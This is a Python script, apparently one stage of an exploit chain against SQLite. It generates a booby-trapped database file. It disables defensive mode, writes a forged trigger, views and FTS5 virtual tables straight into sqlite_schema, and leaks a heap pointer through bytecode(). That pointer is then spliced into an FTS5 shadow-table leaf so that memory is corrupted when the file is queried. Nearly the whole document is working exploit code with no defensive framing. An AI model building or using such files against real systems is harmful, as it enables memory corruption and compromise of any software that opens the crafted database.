#!/usr/bin/env python3
"""Step 4: dynamic payload (runtime-leaked pointer inside the FTS5 overflow header).
Pass 1 (single statement, CTE):
  pdyn = p_data (ty shadow rows) with the sentinel leaf's 8-byte Fts5Data.p replaced
         by LE64(vtab_leak - SUB), where vtab_leak comes from bytecode('SELECT rowid FROM ft').
  pwn  = table(z) (sink for the trigger).
Pass 2: vtab tx, vtab v (vacuum_db) + trigger that fills tx/v shadow tables and runs
  SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y.
XZone sim: sim_xz run db out.
Usage: gen_dyn.py <src_join.db> <out.db> [SUB]"""
import os, subprocess, sys

SQLITE = "/tmp/dyn-payload/sqlite3_354"
SRC = sys.argv[1] if len(sys.argv) > 1 else "/tmp/dyn-payload/xz_2048_fake.db"
DB = sys.argv[2] if len(sys.argv) > 2 else "/tmp/dyn-payload/s4.db"
SUB = int(sys.argv[3]) if len(sys.argv) > 3 else 14   # p = leak - SUB
import sqlite3 as _sq
_c = _sq.connect(SRC)
LEAF_ID, _blk = _c.execute("SELECT id, block FROM ty_data WHERE length(block) > 100 ORDER BY id LIMIT 1").fetchone()
_HDR = bytes.fromhex("a0535300000000001600000016000000")
HDR_OFF = _blk.find(_HDR)
assert HDR_OFF > 0, "static header not found in ty leaf"
_c.close()


def run(db, sql):
    p = subprocess.run([SQLITE, db], input=sql, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s\n%s" % (p.returncode, p.stderr, p.stdout))
    return p


if os.path.exists(DB):
    os.remove(DB)
sql = """.dbconfig defensive off
ATTACH '%s' AS s;
CREATE TABLE p_tx_data(id INTEGER PRIMARY KEY, block BLOB);
INSERT INTO p_tx_data SELECT * FROM s.tx_data;
CREATE TABLE p_tx_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
INSERT INTO p_tx_idx SELECT * FROM s.tx_idx;
CREATE TABLE p_tx_docsize(id INTEGER PRIMARY KEY, sz BLOB);
INSERT INTO p_tx_docsize SELECT * FROM s.tx_docsize;
CREATE TABLE p_tx_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_tx_config SELECT * FROM s.tx_config;
CREATE TABLE p_data(id INTEGER PRIMARY KEY, block BLOB);
INSERT INTO p_data SELECT * FROM s.ty_data;
CREATE TABLE p_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
INSERT INTO p_idx SELECT * FROM s.ty_idx;
CREATE TABLE p_docsize(id INTEGER PRIMARY KEY, sz BLOB);
INSERT INTO p_docsize SELECT * FROM s.ty_docsize;
CREATE TABLE p_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_config SELECT * FROM s.ty_config;
DETACH s;
CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft(a) VALUES('hello world');
CREATE TABLE go(x);
INSERT INTO go VALUES(1);
CREATE VIEW lp AS SELECT 'decoy_lp' AS v WHERE 0;
CREATE VIEW pdyn AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW pwn AS SELECT 'decoy_pwn' AS z WHERE 0;
CREATE VIEW tx_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW tx_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW tx_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW tx_config AS SELECT 1 AS k, 2 AS v WHERE 0;
CREATE VIEW v_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW v_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW v_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW v_config AS SELECT 1 AS k, 2 AS v WHERE 0;
""" % SRC
run(DB, sql)

trig = ("CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
        "INSERT INTO pwn SELECT 'leak:'||v FROM lp; "
        "DELETE FROM tx_data; INSERT INTO tx_data SELECT * FROM p_tx_data; "
        "DELETE FROM tx_idx; INSERT INTO tx_idx SELECT * FROM p_tx_idx; "
        "DELETE FROM tx_docsize; INSERT INTO tx_docsize SELECT * FROM p_tx_docsize; "
        "DELETE FROM tx_config; INSERT INTO tx_config SELECT * FROM p_tx_config; "
        "DELETE FROM v_data; INSERT INTO v_data SELECT * FROM pdyn; "
        "DELETE FROM v_idx; INSERT INTO v_idx SELECT * FROM p_idx; "
        "DELETE FROM v_docsize; INSERT INTO v_docsize SELECT * FROM p_docsize; "
        "DELETE FROM v_config; INSERT INTO v_config SELECT * FROM p_config; "
        "INSERT INTO pwn SELECT 'row:'||x.rowid FROM tx('a*') AS x CROSS JOIN v('a*') AS y; "
        "END")
esc = lambda s: s.replace("'", "''")
ios = "CREATE VIRTUAL TABLE %s USING fts5(c0, content='')"
pdyn_sql = (
    "CREATE TABLE IF NOT EXISTS pdyn AS WITH RECURSIVE "
    "leak(v) AS (SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'), "
    "hexs(s) AS (SELECT upper(substr(v,6)) FROM leak WHERE v LIKE 'vtab:%'), "
    "c(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr('0123456789ABCDEF', substr(hexs.s,i,1)) - 1 FROM c, hexs WHERE i <= length(hexs.s)), "
    "ptr(b) AS (SELECT unhex(substr(x,15,2)||substr(x,13,2)||substr(x,11,2)||substr(x,9,2)||"
    "substr(x,7,2)||substr(x,5,2)||substr(x,3,2)||substr(x,1,2)) FROM (SELECT printf('%016X', n-@SUB@) AS x FROM c ORDER BY i DESC LIMIT 1)) "
    "SELECT id, CASE WHEN id=@LEAF@ THEN unhex(hex(substr(block,1,@OFF@))||hex((SELECT b FROM ptr))||'3A1900003A190000'||hex(substr(block,@OFF16@))) ELSE block END AS block FROM p_data"
).replace('@SUB@', str(SUB)).replace('@LEAF@', str(LEAF_ID)).replace('@OFF16@', str(HDR_OFF + 17)).replace('@OFF9@', str(HDR_OFF + 9)).replace('@OFF@', str(HDR_OFF))
lp_sql = "CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'"
trap = [".dbconfig defensive off", "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',3,'%s');" % esc(lp_sql),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pdyn','pdyn',3,'%s');" % esc(pdyn_sql),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,'CREATE TABLE IF NOT EXISTS pwn(z)');",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','txcreate','tx',0,'%s');" % esc(ios % 'tx'),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'%s');" % esc(ios % 'v'),
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','go',0,'%s');" % esc(trig),
        "PRAGMA writable_schema=RESET;"]
run(DB, "\n".join(trap) + "\n")
print("built", DB)
